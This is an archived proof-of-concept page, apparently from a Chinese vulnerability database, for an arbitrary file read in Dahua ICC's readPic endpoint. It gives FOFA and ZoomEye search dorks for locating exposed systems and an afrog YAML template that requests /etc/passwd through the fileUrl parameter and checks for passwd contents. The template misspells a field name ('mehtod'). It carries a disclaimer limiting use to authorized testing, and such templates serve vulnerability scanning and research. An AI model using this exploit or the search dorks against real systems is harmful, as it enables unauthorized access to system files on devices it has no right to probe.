---
title: 'dahua-icc-readpic-fileread: Dahua Icc Readpic File Read'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: Dahua Icc Readpic File Read
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-icc-readpic-fileread.yaml
biupoc_url: https://poc.biu.life/ti/VN4gIT1b1VlC-v4jI2bMiINmJSkQlz-eAUcLO2vyjpNMA_eMf7ekNJK8Enk-qMd74Y9NZf8dhXXRMv_YapaKgOn5
references:
- https://github.com/fliggyaa/fscanpoc
- https://cn-sec.com/archives/2186137.html
- https://github.com/SleepingBag945/dddd
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://s4e.io/tools/dahua-icc-information-disclosure-scanner
---

# dahua-icc-readpic-fileread: Dahua Icc Readpic File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VN4gIT1b1VlC-v4jI2bMiINmJSkQlz-eAUcLO2vyjpNMA_eMf7ekNJK8Enk-qMd74Y9NZf8dhXXRMv_YapaKgOn5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dahua Icc Readpic File Read
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Read Dahua Icc filefofa: body="*客户端会小于800*"zoomeye: *客户端会小于800*

## PoC

```yaml
id: dahua-icc-readpic-fileread

info:
  name: Dahua Icc Readpic File Read
  author: zan8in
  severity: high
  verified: true
  description: |-
    Read Dahua Icc file
    fofa: body="*客户端会小于800*"
    zoomeye: *客户端会小于800*
  tags: dahua,fileread
  created: 2023/11/01

rules:
  r0:
    request:
      mehtod: GET
      path: /evo-apigw/evo-cirs/file/readPic?fileUrl=file:/etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_dahua-icc-readpic-fileread-dahua-icc-readpic-file-read.yaml`](../../pocs/2025/2025_dahua-icc-readpic-fileread-dahua-icc-readpic-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-icc-readpic-fileread.yaml
- https://github.com/fliggyaa/fscanpoc
- https://cn-sec.com/archives/2186137.html
- https://github.com/SleepingBag945/dddd
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://s4e.io/tools/dahua-icc-information-disclosure-scanner
